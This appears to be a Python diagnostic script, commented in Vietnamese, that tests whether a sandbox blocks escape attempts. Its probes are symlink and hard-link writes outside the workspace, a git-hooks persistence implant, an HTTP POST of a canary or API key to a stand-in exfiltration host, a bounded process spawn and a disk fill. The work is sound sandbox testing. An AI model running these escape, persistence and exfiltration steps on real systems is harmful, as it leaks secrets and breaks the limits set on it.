"""Chẩn đoán 3.4: tái hiện thao tác lõi của từng probe và in errno/thông báo GỐC.
Dùng để phân loại blocked thật hay blocked giả. Chạy trong srt hoặc Docker.

  srt --settings lab/srt-allow.json -- python3 probes/probes_diag.py "$LOGIX_API_KEY"
"""
import errno as E
import os
import sys
import urllib.error
import urllib.request

CANARY = sys.argv[1] if len(sys.argv) > 1 else "LOGIX_CANARY_0000000000000000"
OUTSIDE = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))
WS = os.environ.get("D24_WORKSPACE", os.path.abspath("workspace"))
GITHOOKS = os.environ.get("D24_GITHOOKS", os.path.join(os.getcwd(), ".git", "hooks"))
EXFIL = os.environ.get("D24_EXFIL_URL", "http://exfil.lab:8099/collect")


def show(name, fn):
    try:
        r = fn()
        print(f"{name}: NO-ERROR -> {r}")
    except urllib.error.HTTPError as e:
        print(f"{name}: HTTPError code={e.code} reason={e.reason}")
    except urllib.error.URLError as e:
        print(f"{name}: URLError reason={e.reason}")
    except OSError as e:
        en = E.errorcode.get(e.errno, "?")
        print(f"{name}: OSError errno={e.errno}({en}) strerror={e.strerror!r}")
    except Exception as e:  # noqa
        print(f"{name}: {type(e).__name__}: {e}")


def t_symlink():
    link = os.path.join(WS, "diag_symlink")
    if os.path.lexists(link):
        os.remove(link)
    try:
        os.symlink(OUTSIDE, link)
        with open(link, "a") as f:
            f.write("x")
        return "wrote-through"
    finally:
        if os.path.lexists(link):
            os.remove(link)


def t_hardlink():
    link = os.path.join(WS, "diag_hardlink")
    if os.path.lexists(link):
        os.remove(link)
    try:
        os.link(OUTSIDE, link)
        with open(link, "a") as f:
            f.write("x")
        return "wrote-through"
    finally:
        if os.path.lexists(link):
            os.remove(link)


def t_githooks():
    tgt = os.path.join(GITHOOKS, "diag-persist")
    existed = os.path.exists(tgt)
    try:
        with open(tgt, "w") as f:
            f.write("# inert\n")
        return "wrote-implant"
    finally:
        if not existed and os.path.lexists(tgt):
            os.remove(tgt)


def t_exfil():
    urllib.request.urlopen(EXFIL, data=CANARY.encode(), timeout=3)
    return "sent"


def t_fork():                # co gioi han: toi da 200 process, kill ngay
    import subprocess
    procs = []
    try:
        for _ in range(200):
            procs.append(subprocess.Popen(["sleep", "1"]))
        return f"spawned {len(procs)}"
    finally:
        for p in procs:
            p.kill(); p.wait()


def t_disk():                # ghi toi da 64 MiB vao tmpfs, tu xoa
    p = os.path.join(WS, "diag_fill.bin")
    try:
        with open(p, "wb") as f:
            for _ in range(64):
                f.write(os.urandom(1 << 20)); f.flush()
        return "wrote 64MiB"
    finally:
        if os.path.isfile(p):
            os.remove(p)


show("symlink_traversal", t_symlink)
show("hard_link", t_hardlink)
show("git_hooks_persist", t_githooks)
show("exfiltration", t_exfil)
show("fork_bomb", t_fork)
show("disk_fill", t_disk)
